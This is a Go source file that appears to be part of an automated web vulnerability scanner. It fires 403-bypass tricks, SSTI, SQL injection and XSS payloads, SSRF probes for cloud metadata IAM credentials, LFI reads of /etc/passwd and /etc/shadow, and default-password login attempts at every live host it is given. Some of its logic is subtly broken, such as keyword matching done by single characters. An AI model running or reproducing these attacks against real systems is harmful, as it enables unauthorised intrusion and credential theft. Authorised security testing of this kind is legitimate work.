package scanner

import (
	"fmt"
	"net/url"
	"os"
	"os/exec"
	"strconv"
	"strings"
	"sync"
	"time"

	"autohunter/pkg/utils"
)

// ═══════════════════════════════════════════════
// PHASE 4 — 403 Bypass
// ═══════════════════════════════════════════════
func Phase403Bypass(outDir string, cfg *utils.Config, log *utils.Logger) {
	log.Phase("PHASE 4: 403 Bypass Fuzzing...")
	out := outDir + "/403_bypass.txt"
	os.WriteFile(out, nil, 0644)

	alive, _ := utils.ReadLines(outDir + "/alive_subs.txt")
	if len(alive) == 0 {
		log.Warn("No alive hosts — skipping 403 bypass")
		return
	}

	client := utils.NewHTTPClient(cfg.Timeout)

	// Find 403 hosts
	var forbidden []string
	for _, base := range alive {
		base = strings.TrimRight(base, "/")
		r, err := utils.Probe(client, "GET", base+"/", cfg.UserAgent, nil, "")
		if err == nil && r.StatusCode == 403 {
			forbidden = append(forbidden, base)
		}
	}
	log.Successf("403 hosts found: %d", len(forbidden))

	bypassPaths := []string{
		"%2f", "/%2f/", "/.", "/./",
		"//", "..;/", "/%20", "/?x",
	}
	bypassHeaders := map[string]string{
		"X-Original-URL":            "/",
		"X-Rewrite-URL":             "/",
		"X-Custom-IP-Authorization": "127.0.0.1",
		"X-Forwarded-For":           "127.0.0.1",
		"X-Remote-IP":               "127.0.0.1",
		"X-Originating-IP":          "127.0.0.1",
		"X-Remote-Addr":             "127.0.0.1",
		"X-Client-IP":               "127.0.0.1",
		"X-Real-IP":                 "127.0.0.1",
	}

	sem := make(chan struct{}, cfg.Threads)
	var wg sync.WaitGroup

	for _, base := range forbidden {
		for _, bp := range bypassPaths {
			wg.Add(1)
			go func(b, path string) {
				defer wg.Done()
				sem <- struct{}{}
				defer func() { <-sem }()
				r, err := utils.Probe(client, "GET", b+path, cfg.UserAgent, nil, "")
				if err != nil || r.StatusCode != 200 || r.BodySize < 100 {
					return
				}
				line := fmt.Sprintf("[403-BYPASS-PATH] %s%s → %d (%dB)", b, path, r.StatusCode, r.BodySize)
				log.Finding(line)
				utils.WriteLines(out, []string{line})
			}(base, bp)
		}
		for hdr, val := range bypassHeaders {
			wg.Add(1)
			go func(b, h, v string) {
				defer wg.Done()
				sem <- struct{}{}
				defer func() { <-sem }()
				r, err := utils.Probe(client, "GET", b+"/", cfg.UserAgent, map[string]string{h: v}, "")
				if err != nil || r.StatusCode != 200 || r.BodySize < 100 {
					return
				}
				line := fmt.Sprintf("[403-BYPASS-HDR] %s | %s: %s → %d", b, h, v, r.StatusCode)
				log.Finding(line)
				utils.WriteLines(out, []string{line})
			}(base, hdr, val)
		}
	}
	wg.Wait()

	hits, _ := utils.ReadLines(out)
	log.Successf("403 bypass findings: %d → %s", len(hits), out)
}

// ═══════════════════════════════════════════════
// PHASE 5 — Directory Fuzzing (ffuf)
// ═══════════════════════════════════════════════
func PhaseFuzz(outDir string, cfg *utils.Config, log *utils.Logger) {
	log.Phase("PHASE 5: Directory Fuzzing...")
	out := outDir + "/fuzz_hits.txt"
	os.WriteFile(out, nil, 0644)

	if _, err := exec.LookPath("ffuf"); err != nil {
		log.Warn("ffuf not found — skipping")
		return
	}
	alive, _ := utils.ReadLines(outDir + "/alive_subs.txt")
	if len(alive) == 0 {
		log.Warn("No alive hosts — skipping fuzz")
		return
	}
	wordlist := cfg.ActiveWordlist()

	for i, sub := range alive {
		sub = strings.TrimRight(sub, "/")
		log.Infof("  [%d/%d] %s", i+1, len(alive), sub)
		tmp := fmt.Sprintf("/tmp/ffuf_%d_%d.json", os.Getpid(), i)

		exec.Command("ffuf",
			"-u", sub+"/FUZZ",
			"-w", wordlist,
			"-t", strconv.Itoa(cfg.Threads),
			"-p", fmt.Sprintf("%.1f", cfg.Delay),
			"-H", "User-Agent: "+cfg.UserAgent,
			"-mc", "200,204,301,302,403",
			"-fc", "404", "-fw", "0",
			"-s", "-sa",
			"-o", tmp, "-of", "json",
		).Run()

		if utils.FileExists(tmp) {
			parseFFUF(tmp, out)
			os.Remove(tmp)
		}
	}
	hits, _ := utils.ReadLines(out)
	log.Successf("Fuzz hits: %d → %s", len(hits), out)
}

func parseFFUF(jsonFile, outFile string) {
	data, err := os.ReadFile(jsonFile)
	if err != nil {
		return
	}
	s := string(data)
	// Extract each result block
	for _, block := range strings.Split(s, `"url":"`) {
		end := strings.Index(block, `"`)
		if end < 5 {
			continue
		}
		u := block[:end]
		if !strings.HasPrefix(u, "http") {
			continue
		}
		status := jsonField(s, "status")
		length := jsonField(s, "length")
		line := fmt.Sprintf("[%s] [%sB] %s", status, length, u)
		utils.WriteLines(outFile, []string{line})
	}
}

func jsonField(s, key string) string {
	needle := `"` + key + `":`
	idx := strings.Index(s, needle)
	if idx < 0 {
		return "?"
	}
	rest := strings.TrimSpace(s[idx+len(needle):])
	end := strings.IndexAny(rest, ",}")
	if end < 0 {
		return "?"
	}
	return strings.Trim(rest[:end], `"`)
}

// ═══════════════════════════════════════════════
// PHASE 6 — SSTI Detection
// ═══════════════════════════════════════════════
func PhaseSSTI(domain, outDir string, cfg *utils.Config, log *utils.Logger) {
	log.Phase("PHASE 6: SSTI Detection...")
	out := outDir + "/ssti_findings.txt"
	os.WriteFile(out, nil, 0644)

	params, _ := utils.ReadLines(outDir + "/" + domain + "_params.txt")
	if len(params) == 0 {
		log.Warn("No param endpoints — skipping SSTI")
		return
	}

	type sstipayload struct {
		payload  string
		expected string
	}
	payloads := []sstipayload{
		{"{{5*5}}", "25"},
		{"{{5*'5'}}", "5555555"},
		{"${7*7}", "49"},
		{"#{7*7}", "49"},
		{"<%= 7*7 %>", "49"},
		{"${{7*7}}", "49"},
		{"{%=7*7%}", "49"},
		{"{{config}}", "SECRET_KEY"},
		{"{{request}}", "environ"},
	}

	client := utils.NewHTTPClient(cfg.Timeout)
	sem := make(chan struct{}, cfg.Threads)
	var wg sync.WaitGroup

	for _, param := range params {
		for _, p := range payloads {
			wg.Add(1)
			go func(endpoint, payload, expected string) {
				defer wg.Done()
				sem <- struct{}{}
				defer func() { <-sem }()
				u := endpoint + url.QueryEscape(payload)
				r, err := utils.Probe(client, "GET", u, cfg.UserAgent, nil, "")
				if err != nil {
					return
				}
				if strings.Contains(r.Body, expected) {
					line := fmt.Sprintf("[SSTI] %s | payload:%s → contains:%s", u, payload, expected)
					log.Finding(line)
					utils.WriteLines(out, []string{line})
				}
			}(param, p.payload, p.expected)
		}
	}
	wg.Wait()
	hits, _ := utils.ReadLines(out)
	log.Successf("SSTI findings: %d → %s", len(hits), out)
}

// ═══════════════════════════════════════════════
// PHASE 7 — SQL Injection
// ═══════════════════════════════════════════════
func PhaseSQLi(domain, outDir string, cfg *utils.Config, log *utils.Logger) {
	log.Phase("PHASE 7: SQL Injection Detection...")
	out := outDir + "/sqli_findings.txt"
	os.WriteFile(out, nil, 0644)

	params, _ := utils.ReadLines(outDir + "/" + domain + "_params.txt")
	if len(params) == 0 {
		log.Warn("No param endpoints — skipping SQLi")
		return
	}

	errorPayloads := []string{
		"'", "'--", "'/*", "\"",
		"1' OR '1'='1", "1' OR 1=1--",
		"' OR 1=1#", "') OR ('1'='1",
	}
	timePayloads := []string{
		"' AND SLEEP(5)--",
		"1' WAITFOR DELAY '0:0:5'--",
		"'; SELECT SLEEP(5)--",
	}
	errorSigs := []string{
		"SQL syntax", "mysql_fetch", "ORA-", "PostgreSQL.*ERROR",
		"Warning.*mysql", "Unclosed quotation mark", "SQLSTATE",
		"You have an error in your SQL", "ODBC SQL Server",
		"Microsoft OLE DB", "SQLite3", "syntax error",
	}

	client := utils.NewHTTPClient(cfg.Timeout)
	sem := make(chan struct{}, cfg.Threads)
	var wg sync.WaitGroup

	for _, param := range params {
		for _, pl := range errorPayloads {
			wg.Add(1)
			go func(endpoint, payload string) {
				defer wg.Done()
				sem <- struct{}{}
				defer func() { <-sem }()
				u := endpoint + url.QueryEscape(payload)
				r, err := utils.Probe(client, "GET", u, cfg.UserAgent, nil, "")
				if err != nil {
					return
				}
				for _, sig := range errorSigs {
					if strings.Contains(r.Body, sig) {
						line := fmt.Sprintf("[SQLI-ERROR] %s | sig:%s", u, sig)
						log.Finding(line)
						utils.WriteLines(out, []string{
							line,
							fmt.Sprintf("  → sqlmap -u \"%s\" --dbs", u),
						})
						return
					}
				}
			}(param, pl)
		}
		for _, pl := range timePayloads {
			wg.Add(1)
			go func(endpoint, payload string) {
				defer wg.Done()
				sem <- struct{}{}
				defer func() { <-sem }()
				u := endpoint + url.QueryEscape(payload)
				start := time.Now()
				_, err := utils.Probe(client, "GET", u, cfg.UserAgent, nil, "")
				if err == nil && time.Since(start).Milliseconds() > 4500 {
					line := fmt.Sprintf("[SQLI-BLIND] %s | %dms", u, time.Since(start).Milliseconds())
					log.Finding(line)
					utils.WriteLines(out, []string{line})
				}
			}(param, pl)
		}
	}
	wg.Wait()
	hits, _ := utils.ReadLines(out)
	log.Successf("SQLi findings: %d → %s", len(hits), out)
}

// ═══════════════════════════════════════════════
// PHASE 8 — XSS Detection
// ═══════════════════════════════════════════════
func PhaseXSS(domain, outDir string, cfg *utils.Config, log *utils.Logger) {
	log.Phase("PHASE 8: XSS Detection...")
	out := outDir + "/xss_findings.txt"
	os.WriteFile(out, nil, 0644)

	params, _ := utils.ReadLines(outDir + "/" + domain + "_params.txt")
	if len(params) == 0 {
		log.Warn("No param endpoints — skipping XSS")
		return
	}

	// dalfox preferred
	if _, err := exec.LookPath("dalfox"); err == nil {
		log.Info("Running dalfox...")
		pFile := outDir + "/xss_params.txt"
		utils.WriteLines(pFile, params)
		exec.Command("dalfox", "file", pFile, "--silence", "--no-color", "-o", out).Run()
		os.Remove(pFile)
		hits, _ := utils.ReadLines(out)
		log.Successf("dalfox XSS: %d → %s", len(hits), out)
		return
	}

	log.Warn("dalfox not found — manual XSS probe")
	payloads := []string{
		`<script>alert(1)</script>`,
		`"><script>alert(1)</script>`,
		`<img src=x onerror=alert(1)>`,
		`<svg onload=alert(1)>`,
		`"><img src=x onerror=alert(1)>`,
		`<body onload=alert(1)>`,
	}
	indicators := []string{"onerror=alert", "onload=alert", "<script>alert", "onfocus=alert"}

	client := utils.NewHTTPClient(cfg.Timeout)
	sem := make(chan struct{}, cfg.Threads)
	var wg sync.WaitGroup

	for _, param := range params {
		for _, pl := range payloads {
			wg.Add(1)
			go func(endpoint, payload string) {
				defer wg.Done()
				sem <- struct{}{}
				defer func() { <-sem }()
				u := endpoint + url.QueryEscape(payload)
				r, err := utils.Probe(client, "GET", u, cfg.UserAgent, nil, "")
				if err != nil {
					return
				}
				bl := strings.ToLower(r.Body)
				for _, ind := range indicators {
					if strings.Contains(bl, ind) {
						line := fmt.Sprintf("[XSS] %s | payload:%s", u, payload)
						log.Finding(line)
						utils.WriteLines(out, []string{line})
						return
					}
				}
			}(param, pl)
		}
	}
	wg.Wait()
	hits, _ := utils.ReadLines(out)
	log.Successf("XSS findings: %d → %s", len(hits), out)
}

// ═══════════════════════════════════════════════
// PHASE 9 — SSRF / LFI
// ═══════════════════════════════════════════════
func PhaseSSRFLFI(domain, outDir string, cfg *utils.Config, log *utils.Logger) {
	log.Phase("PHASE 9: SSRF / LFI Detection...")
	out := outDir + "/ssrf_lfi_findings.txt"
	os.WriteFile(out, nil, 0644)

	params, _ := utils.ReadLines(outDir + "/" + domain + "_params.txt")
	if len(params) == 0 {
		log.Warn("No param endpoints — skipping SSRF/LFI")
		return
	}

	canary := cfg.InteractshURL
	if canary == "" {
		log.Warn("No interactsh URL — OOB SSRF detection disabled")
		canary = "example-canary.com"
	}

	ssrfPayloads := []string{
		"http://" + canary,
		"https://" + canary,
		"http://169.254.169.254/latest/meta-data/",
		"http://169.254.169.254/latest/meta-data/iam/security-credentials/",
		"http://metadata.google.internal/computeMetadata/v1/?recursive=true",
		"http://100.100.100.200/latest/meta-data/",
		"http://127.0.0.1",
		"dict://127.0.0.1:6379/info",
		"file:///etc/passwd",
	}
	lfiPayloads := []string{
		"../../../../etc/passwd",
		"../../../etc/passwd",
		"/etc/passwd",
		"....//....//....//etc/passwd",
		"..%2F..%2F..%2Fetc%2Fpasswd",
		"/proc/self/environ",
		"/proc/self/cmdline",
		"../../../../etc/shadow",
	}
	cloudSigs := []string{"ami-id", "instance-id", "local-ipv4", "security-credentials", "computeMetadata"}
	lfiSigs   := []string{"root:x:0:0", "daemon:", "/bin/bash", "DOCUMENT_ROOT", "HTTP_USER_AGENT"}

	client := utils.NewHTTPClient(cfg.Timeout)
	sem := make(chan struct{}, cfg.Threads)
	var wg sync.WaitGroup

	for _, param := range params {
		for _, pl := range ssrfPayloads {
			wg.Add(1)
			go func(endpoint, payload string) {
				defer wg.Done()
				sem <- struct{}{}
				defer func() { <-sem }()
				u := endpoint + url.QueryEscape(payload)
				r, err := utils.Probe(client, "GET", u, cfg.UserAgent, nil, "")
				if err != nil {
					return
				}
				for _, sig := range cloudSigs {
					if strings.Contains(r.Body, sig) {
						line := fmt.Sprintf("[SSRF-META] %s | sig:%s", u, sig)
						log.Finding(line)
						utils.WriteLines(out, []string{line})
						return
					}
				}
			}(param, pl)
		}
		for _, pl := range lfiPayloads {
			wg.Add(1)
			go func(endpoint, payload string) {
				defer wg.Done()
				sem <- struct{}{}
				defer func() { <-sem }()
				u := endpoint + url.QueryEscape(payload)
				r, err := utils.Probe(client, "GET", u, cfg.UserAgent, nil, "")
				if err != nil {
					return
				}
				for _, sig := range lfiSigs {
					if strings.Contains(r.Body, sig) {
						line := fmt.Sprintf("[LFI] %s | sig:%s", u, sig)
						log.Finding(line)
						utils.WriteLines(out, []string{line})
						return
					}
				}
			}(param, pl)
		}
	}
	wg.Wait()
	hits, _ := utils.ReadLines(out)
	log.Successf("SSRF/LFI findings: %d → %s", len(hits), out)
}

// ═══════════════════════════════════════════════
// PHASE 10 — Authentication Bypass
// ═══════════════════════════════════════════════
func PhaseAuthBypass(outDir string, cfg *utils.Config, log *utils.Logger) {
	log.Phase("PHASE 10: Authentication Bypass...")
	out := outDir + "/auth_bypass.txt"
	os.WriteFile(out, nil, 0644)

	alive, _ := utils.ReadLines(outDir + "/alive_subs.txt")
	fuzzHits, _ := utils.ReadLines(outDir + "/fuzz_hits.txt")

	panelPaths := []string{
		"admin", "admin/login", "login", "signin",
		"dashboard", "panel", "wp-admin", "wp-login.php",
		"administrator", "manage", "console", "portal",
		"cp", "cpanel", "auth", "user/login", "account/login",
	}

	seen := map[string]bool{}
	var targets []string
	for _, line := range fuzzHits {
		ll := strings.ToLower(line)
		if !strings.ContainsAny(ll, "admin,login,dashboard,panel,console,portal") {
			continue
		}
		for _, f := range strings.Fields(line) {
			if strings.HasPrefix(f, "http") && !seen[f] {
				seen[f] = true
				targets = append(targets, f)
			}
		}
	}
	for _, base := range alive {
		base = strings.TrimRight(base, "/")
		for _, path := range panelPaths {
			u := base + "/" + path
			if !seen[u] {
				seen[u] = true
				targets = append(targets, u)
			}
		}
	}

	defaultCreds := []struct{ user, pass string }{
		{"admin", "admin"}, {"admin", "password"}, {"admin", "123456"},
		{"admin", "admin123"}, {"admin", ""}, {"admin", "letmein"},
		{"root", "root"}, {"root", "toor"}, {"test", "test"},
		{"administrator", "administrator"}, {"admin", "admin@123"},
	}

	client := utils.NewHTTPClient(cfg.Timeout)
	sem := make(chan struct{}, 5)
	var wg sync.WaitGroup

	for _, target := range targets {
		wg.Add(1)
		go func(u string) {
			defer wg.Done()
			sem <- struct{}{}
			defer func() { <-sem }()

			r, err := utils.Probe(client, "GET", u, cfg.UserAgent, nil, "")
			if err != nil {
				return
			}
			bl := strings.ToLower(r.Body)
			if !strings.Contains(bl, "password") && !strings.Contains(bl, "login") {
				return
			}

			for _, cred := range defaultCreds {
				body := fmt.Sprintf("username=%s&password=%s",
					url.QueryEscape(cred.user), url.QueryEscape(cred.pass))
				resp, err := utils.Probe(client, "POST", u, cfg.UserAgent,
					map[string]string{"Content-Type": "application/x-www-form-urlencoded"}, body)
				if err != nil {
					continue
				}
				rl := strings.ToLower(resp.Body)
				loc := strings.ToLower(resp.Headers.Get("Location"))
				if strings.Contains(rl, "dashboard") || strings.Contains(rl, "logout") ||
					(resp.StatusCode == 302 && !strings.Contains(loc, "login")) {
					line := fmt.Sprintf("[AUTH-BYPASS] %s | %s:%s → %d",
						u, cred.user, cred.pass, resp.StatusCode)
					log.Finding(line)
					utils.WriteLines(out, []string{line})
					return
				}
			}
		}(target)
	}
	wg.Wait()
	hits, _ := utils.ReadLines(out)
	log.Successf("Auth bypass findings: %d → %s", len(hits), out)
}

// ═══════════════════════════════════════════════
// PHASE 11 — IDOR / Privilege Escalation
// ═══════════════════════════════════════════════
func PhaseIDOR(domain, outDir string, cfg *utils.Config, log *utils.Logger) {
	log.Phase("PHASE 11: IDOR / Privilege Escalation...")
	out := outDir + "/idor_findings.txt"
	os.WriteFile(out, nil, 0644)

	params, _ := utils.ReadLines(outDir + "/" + domain + "_params.txt")
	if len(params) == 0 {
		log.Warn("No param endpoints — skipping IDOR")
		return
	}

	idorParams := []string{
		"id", "user_id", "userId", "account_id", "uid",
		"profile_id", "order_id", "invoice_id", "document_id",
		"customer_id", "member_id", "record_id", "ticket_id",
		"role", "permission", "access_level", "group_id",
		"org_id", "company_id", "team_id",
	}
	testValues := []string{"1", "2", "0", "100", "1337", "-1"}

	client := utils.NewHTTPClient(cfg.Timeout)
	sem := make(chan struct{}, cfg.Threads)
	var wg sync.WaitGroup

	for _, param := range params {
		for _, idp := range idorParams {
			if !strings.Contains(strings.ToLower(param), idp+"=") {
				continue
			}
			wg.Add(1)
			go func(endpoint, iparam string) {
				defer wg.Done()
				sem <- struct{}{}
				defer func() { <-sem }()

				base, err := utils.Probe(client, "GET", endpoint, cfg.UserAgent, nil, "")
				if err != nil {
					return
				}
				for _, val := range testValues {
					testURL := swapParamValue(endpoint, iparam, val)
					r, err := utils.Probe(client, "GET", testURL, cfg.UserAgent, nil, "")
					if err != nil {
						continue
					}
					diff := absInt(base.BodySize - r.BodySize)
					rl := strings.ToLower(r.Body)
					if diff > 200 && !strings.Contains(rl, "forbidden") &&
						!strings.Contains(rl, "unauthorized") && !strings.Contains(rl, "denied") {
						line := fmt.Sprintf("[IDOR?] %s | %s=%s | diff:%dB", testURL, iparam, val, diff)
						log.Warn(line)
						utils.WriteLines(out, []string{line})
					}
				}
			}(param, idp)
		}
	}
	wg.Wait()
	hits, _ := utils.ReadLines(out)
	log.Successf("IDOR candidates: %d → %s", len(hits), out)
}

func swapParamValue(endpoint, param, newVal string) string {
	parts := strings.SplitN(endpoint, "?", 2)
	if len(parts) != 2 {
		return endpoint
	}
	qparts := strings.Split(parts[1], "&")
	for i, qp := range qparts {
		if strings.HasPrefix(strings.ToLower(qp), strings.ToLower(param)+"=") {
			qparts[i] = param + "=" + newVal
		}
	}
	return parts[0] + "?" + strings.Join(qparts, "&")
}

func absInt(x int) int {
	if x < 0 {
		return -x
	}
	return x
}
